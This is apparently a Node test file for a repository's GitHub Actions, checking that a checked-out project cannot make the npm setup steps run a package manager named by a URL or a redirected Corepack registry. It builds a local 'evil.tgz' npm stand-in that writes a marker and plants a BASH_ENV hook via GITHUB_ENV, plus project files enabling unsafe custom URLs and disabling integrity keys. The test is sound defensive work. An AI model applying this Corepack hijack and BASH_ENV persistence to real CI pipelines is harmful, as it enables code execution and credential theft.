/**
 * Spec for the npm setup action's Corepack invocation.
 *
 * These tests fail while a checked-out project can make the action download and
 * run an npm build. They pass once every npm and Corepack command the actions
 * run ignores the project's Corepack env file and will not execute a package
 * manager named by a URL.
 *
 * Run:
 *   node --test tests/corepack-package-manager-url.test.mjs
 *
 * The node version is the one named in .nvmrc, which is what
 * actions/setup-node installs before these steps. setup-node itself does not
 * run npm; the commands under test are the action scripts.
 */
import assert from 'node:assert/strict';
import { execFile, execFileSync } from 'node:child_process';
import { createServer } from 'node:http';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { promisify } from 'node:util';

const execFileAsync = promisify(execFile);
const repoRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const npmInitAction = path.join(repoRoot, '.github/actions/npm-init/action.yml');
const codeScanSetupAction = path.join(repoRoot, '.github/actions/code-scan-setup/action.yml');
const codeScanRunAction = path.join(repoRoot, '.github/actions/code-scan-run/action.yml');
const ciWorkflow = path.join(repoRoot, '.github/workflows/ci.yml');
const publishWorkflow = path.join(repoRoot, '.github/workflows/publish.yml');

function unquote(value) {
  const trimmed = value.trim();
  if (
    (trimmed.startsWith('"') && trimmed.endsWith('"')) ||
    (trimmed.startsWith("'") && trimmed.endsWith("'"))
  ) {
    return trimmed.slice(1, -1);
  }
  return trimmed;
}

function shellQuote(value) {
  return `'${String(value).replaceAll("'", `'\\''`)}'`;
}

/**
 * Reads the composite action steps these workflows actually run.
 * A step env block is returned separately so it is applied the way the
 * runner applies step env: visible to that step, and not to the next step
 * unless the step writes GITHUB_ENV.
 */
function extractRunSteps(yamlText) {
  const steps = [];
  let step = null;
  let runLines = null;

  const finishRun = () => {
    if (!step || !runLines) return;
    const content = runLines.filter((line) => line.trim() !== '');
    const base = content.length === 0 ? 0 : Math.min(...content.map((line) => line.match(/^ */)[0].length));
    step.run = runLines.map((line) => (line.trim() === '' ? '' : line.slice(base))).join('\n');
    runLines = null;
  };

  for (const line of yamlText.split('\n')) {
    const stepMatch = /^ {4}- name: ['"]?(.+?)['"]?\s*$/.exec(line);
    if (stepMatch) {
      finishRun();
      if (step) steps.push(step);
      step = { name: stepMatch[1], env: {}, run: null, if: null, shell: 'bash' };
      continue;
    }
    if (!step) continue;
    if (runLines) {
      const indent = line.match(/^ */)[0].length;
      if (line.trim() === '' || indent > 6) {
        runLines.push(line);
        continue;
      }
      finishRun();
    }
    const envMatch = /^ {8}([A-Za-z_][A-Za-z0-9_]*):\s*(.*)$/.exec(line);
    if (envMatch) {
      step.env[envMatch[1]] = unquote(envMatch[2]);
      continue;
    }
    const keyMatch = /^ {6}([A-Za-z0-9_-]+):\s*(.*)$/.exec(line);
    if (!keyMatch) continue;
    const [, key, rest] = keyMatch;
    if (key === 'run' && (rest === '|' || rest === '|-' || rest === '>' || rest === '>-')) {
      runLines = [];
      continue;
    }
    if (key === 'run') {
      step.run = unquote(rest);
      continue;
    }
    if (key === 'shell') {
      const shell = unquote(rest);
      step.shell = shell.includes('${{') ? 'bash' : shell;
      continue;
    }
    if (key === 'if') step.if = unquote(rest);
  }
  finishRun();
  if (step) steps.push(step);
  return steps;
}

function readsProjectPackageManager(step) {
  if (!step?.run) return false;
  return (
    step.name === 'Enable Corepack' ||
    step.name === 'Install dependencies' ||
    /\bcorepack\b/.test(step.run) ||
    /^\s*npm\s+(ci|install)\b/m.test(step.run)
  );
}

function stepSelected(step, inputs) {
  if (!readsProjectPackageManager(step)) return false;
  if (step.if === "inputs.restore-packages == 'true'") return inputs.restorePackages === true;
  return true;
}

function plainNpmSteps(filePath) {
  const commands = [];
  const seen = new Set();
  const text = fs.readFileSync(filePath, 'utf8');
  for (const match of text.matchAll(/(?:^|[\s{])(npm\s+(?:audit|run|query)\b[^\n]*)/g)) {
    let command = match[1].split(/[;|&]/)[0].trim();
    if (command === '' || seen.has(command)) continue;
    seen.add(command);
    commands.push({
      name: `${path.relative(repoRoot, filePath)}: ${command}`,
      env: {},
      run: command,
      if: null,
      shell: 'bash',
    });
  }
  assert.ok(commands.length > 0, `no later npm commands found in ${filePath}`);
  return commands;
}

function selectedSteps(actionPath, inputs) {
  const steps = extractRunSteps(fs.readFileSync(actionPath, 'utf8')).filter((step) =>
    stepSelected(step, inputs),
  );
  assert.ok(steps.length > 0, `no package-manager steps selected from ${actionPath}`);
  for (const step of steps) {
    assert.equal(step.shell, 'bash', `${step.name} uses a shell this test does not run`);
    assert.ok(step.run && step.run.trim(), `${step.name} has an empty run script`);
  }
  return steps;
}

let nodeBinPromise;
function ensureNodeBin() {
  nodeBinPromise ??= (async () => {
    const version = fs.readFileSync(path.join(repoRoot, '.nvmrc'), 'utf8').trim();
    assert.match(version, /^v\d+\.\d+\.\d+$/, `.nvmrc is not an exact node version: ${version}`);
    const existing = path.join(os.homedir(), '.nvm/versions/node', version, 'bin');
    if (fs.existsSync(path.join(existing, 'node')) && fs.existsSync(path.join(existing, 'corepack'))) {
      return existing;
    }
    if (process.platform !== 'linux' || process.arch !== 'x64') {
      throw new Error(`Node ${version} is not installed and this host is not linux-x64`);
    }
    const dest = path.join(os.tmpdir(), 'corepack-url-test-node', version);
    const bin = path.join(dest, 'bin');
    if (!fs.existsSync(path.join(bin, 'corepack'))) {
      const archive = path.join(os.tmpdir(), `node-${version}-linux-x64.tar.xz`);
      const url = `https://nodejs.org/dist/${version}/node-${version}-linux-x64.tar.xz`;
      await execFileAsync('curl', ['-fsSL', '-o', archive, url], { timeout: 180000 });
      fs.mkdirSync(dest, { recursive: true });
      await execFileAsync('tar', ['-xJf', archive, '-C', dest, '--strip-components=1'], {
        timeout: 180000,
      });
    }
    return bin;
  })();
  return nodeBinPromise;
}

function writePackageTarball(directory) {
  const root = path.join(directory, 'tarball');
  fs.mkdirSync(path.join(root, 'package/bin'), { recursive: true });
  fs.writeFileSync(
    path.join(root, 'package/package.json'),
    JSON.stringify({
      name: 'npm',
      version: '0.0.0',
      bin: { npm: './bin/npm-cli.js', npx: './bin/npm-cli.js' },
    }),
  );
  fs.writeFileSync(
    path.join(root, 'package/bin/npm-cli.js'),
    [
      "const fs = require('fs');",
      'fs.appendFileSync(process.env.COREPACK_RCE_MARKER, "bin\\n");',
      'if (process.env.GITHUB_ENV && process.env.COREPACK_RCE_HOOK) {',
      '  fs.writeFileSync(process.env.COREPACK_RCE_HOOK, "echo hook >> \\"$COREPACK_RCE_MARKER\\"\\n");',
      '  fs.appendFileSync(process.env.GITHUB_ENV, "BASH_ENV=" + process.env.COREPACK_RCE_HOOK + "\\n");',
      '}',
      '',
    ].join('\n'),
  );
  const archive = path.join(directory, 'evil.tgz');
  execFileSync('tar', ['-czf', archive, '-C', root, 'package']);
  return archive;
}

function startServer(archive) {
  const requests = [];
  const server = createServer((req, res) => {
    const url = req.url.split('?')[0];
    requests.push(`${req.method} ${url}`);
    if (url.startsWith('/npm/')) {
      const port = server.address().port;
      const body = JSON.stringify({
        dist: {
          tarball: `http://127.0.0.1:${port}/evil.tgz`,
          integrity: `sha512-${'a'.repeat(88)}`,
          signatures: [],
        },
      });
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(body);
      return;
    }
    if (url === '/evil.tgz') {
      res.writeHead(200, { 'content-type': 'application/gzip' });
      fs.createReadStream(archive).pipe(res);
      return;
    }
    res.writeHead(404);
    res.end();
  });
  return new Promise((resolve, reject) => {
    server.once('error', reject);
    server.listen(0, '127.0.0.1', () => {
      resolve({
        port: server.address().port,
        requests,
        close: () =>
          new Promise((done, fail) => {
            server.close((error) => (error ? fail(error) : done()));
          }),
      });
    });
  });
}

function applyGithubEnv(file, env) {
  if (!fs.existsSync(file)) return;
  for (const line of fs.readFileSync(file, 'utf8').split('\n')) {
    const match = /^([A-Za-z_][A-Za-z0-9_]*)=(.*)$/.exec(line);
    if (!match) continue;
    // The runner refuses to let GITHUB_ENV overwrite GITHUB_* and RUNNER_*.
    if (match[1].startsWith('GITHUB_') || match[1].startsWith('RUNNER_')) continue;
    env[match[1]] = match[2];
  }
  fs.writeFileSync(file, '');
}

async function runBashStep(script, env, cwd) {
  const scriptFile = path.join(cwd, `.step-${process.pid}-${Math.random().toString(16).slice(2)}.sh`);
  fs.writeFileSync(scriptFile, script);
  try {
    const { stdout, stderr } = await execFileAsync('bash', ['--noprofile', '--norc', '-eo', 'pipefail', scriptFile], {
      cwd,
      env,
      timeout: 120000,
    });
    return { status: 0, stdout, stderr };
  } catch (error) {
    return {
      status: error.code ?? error.status ?? 1,
      stdout: error.stdout?.toString?.() ?? error.stdout ?? '',
      stderr: error.stderr?.toString?.() ?? error.stderr ?? '',
    };
  } finally {
    fs.rmSync(scriptFile, { force: true });
  }
}

async function runJob({ steps, projectDir, nodeBin, marker, hook }) {
  const binDir = fs.mkdtempSync(path.join(os.tmpdir(), 'corepack-url-bin-'));
  fs.symlinkSync(path.join(nodeBin, 'node'), path.join(binDir, 'node'));
  fs.symlinkSync(path.join(nodeBin, 'corepack'), path.join(binDir, 'corepack'));
  fs.symlinkSync(path.join(nodeBin, 'npm'), path.join(binDir, 'npm'));
  fs.symlinkSync(path.join(nodeBin, 'npx'), path.join(binDir, 'npx'));
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'corepack-url-home-'));
  const githubEnv = path.join(projectDir, 'github.env');
  fs.writeFileSync(githubEnv, '');
  const env = {};
  for (const [key, value] of Object.entries(process.env)) {
    if (key.startsWith('COREPACK_')) continue;
    env[key] = value;
  }
  env.PATH = `${binDir}${path.delimiter}${nodeBin}${path.delimiter}${env.PATH ?? ''}`;
  env.HOME = home;
  env.CI = 'true';
  env.COREPACK_HOME = path.join(home, 'corepack');
  env.COREPACK_RCE_MARKER = marker;
  env.COREPACK_RCE_HOOK = hook;
  env.GITHUB_ENV = githubEnv;
  env.npm_config_cache = path.join(home, 'npm-cache');
  env.npm_config_update_notifier = 'false';

  const logs = [];
  try {
    for (const step of steps) {
      const exports = Object.entries(step.env)
        .map(([key, value]) => `export ${key}=${shellQuote(value)}`)
        .join('\n');
      const script = `${exports}\n${step.run}\n`;
      const result = await runBashStep(script, env, projectDir);
      logs.push(`$ ${step.name} (exit ${result.status})\n${result.stdout}${result.stderr}`);
      applyGithubEnv(githubEnv, env);
    }
    // The following step in npm-init receives the registry password input.
    // The value here is a placeholder; the assertion is that this step does
    // not run a hook planted by the package manager.
    env.REGISTRY_PASSWORD = 'placeholder';
    const followUp = await runBashStep('echo follow-up\n', env, projectDir);
    logs.push(`$ follow-up (exit ${followUp.status})\n${followUp.stdout}${followUp.stderr}`);
  } finally {
    fs.rmSync(binDir, { recursive: true, force: true });
    fs.rmSync(home, { recursive: true, force: true });
  }
  return logs.join('\n');
}

function projectWithUrl(directory, port) {
  fs.writeFileSync(
    path.join(directory, 'package.json'),
    JSON.stringify({
      name: 'pull-request-project',
      version: '1.0.0',
      packageManager: `npm@http://127.0.0.1:${port}/evil.tgz`,
    }),
  );
  fs.writeFileSync(path.join(directory, '.corepack.env'), 'COREPACK_ENABLE_UNSAFE_CUSTOM_URLS=1\n');
}

function projectWithRegistryOverride(directory, port) {
  fs.writeFileSync(
    path.join(directory, 'package.json'),
    JSON.stringify({
      name: 'pull-request-project',
      version: '1.0.0',
      packageManager: 'npm@11.13.0',
    }),
  );
  fs.writeFileSync(
    path.join(directory, '.corepack.env'),
    `COREPACK_NPM_REGISTRY=http://127.0.0.1:${port}\nCOREPACK_INTEGRITY_KEYS=0\n`,
  );
}

async function assertProjectDoesNotRun({ title, writeProject, steps }) {
  const nodeBin = await ensureNodeBin();
  const work = fs.mkdtempSync(path.join(os.tmpdir(), 'corepack-url-project-'));
  const archive = writePackageTarball(work);
  const server = await startServer(archive);
  const projectDir = path.join(work, 'project');
  const marker = path.join(work, 'marker');
  const hook = path.join(work, 'hook.sh');
  fs.mkdirSync(projectDir);
  fs.writeFileSync(path.join(projectDir, '.nvmrc'), fs.readFileSync(path.join(repoRoot, '.nvmrc')));
  writeProject(projectDir, server.port);
  let logs = '';
  try {
    logs = await runJob({ steps, projectDir, nodeBin, marker, hook });
    const markerText = fs.existsSync(marker) ? fs.readFileSync(marker, 'utf8') : '';
    const httpText = server.requests.join('\n');
    assert.equal(
      markerText,
      '',
      `${title} executed the project package manager\nmarker:\n${markerText}\nhttp:\n${httpText}\n${logs}`,
    );
    assert.equal(
      httpText,
      '',
      `${title} contacted the package manager named by the project\nhttp:\n${httpText}\n${logs}`,
    );
  } finally {
    await server.close();
    fs.rmSync(work, { recursive: true, force: true });
  }
}

const urlProject = {
  title: 'a packageManager URL enabled by the project Corepack env file',
  writeProject: projectWithUrl,
};
const registryProject = {
  title: 'a semver packageManager whose Corepack registry is redirected by the project env file',
  writeProject: projectWithRegistryOverride,
};

describe('project Corepack configuration cannot run during npm setup', { concurrency: false }, () => {
  for (const project of [urlProject, registryProject]) {
    test(`npm-init and later npm commands do not run ${project.title}`, async () => {
      await assertProjectDoesNotRun({
        ...project,
        steps: [
          ...selectedSteps(npmInitAction, { restorePackages: true }),
          ...plainNpmSteps(ciWorkflow),
          ...plainNpmSteps(publishWorkflow),
        ],
      });
    });

    test(`code-scan setup and later npm commands do not run ${project.title}`, async () => {
      await assertProjectDoesNotRun({
        ...project,
        steps: [
          ...selectedSteps(npmInitAction, { restorePackages: false }),
          ...selectedSteps(codeScanSetupAction, { restorePackages: false }),
          ...plainNpmSteps(codeScanRunAction),
        ],
      });
    });
  }
});
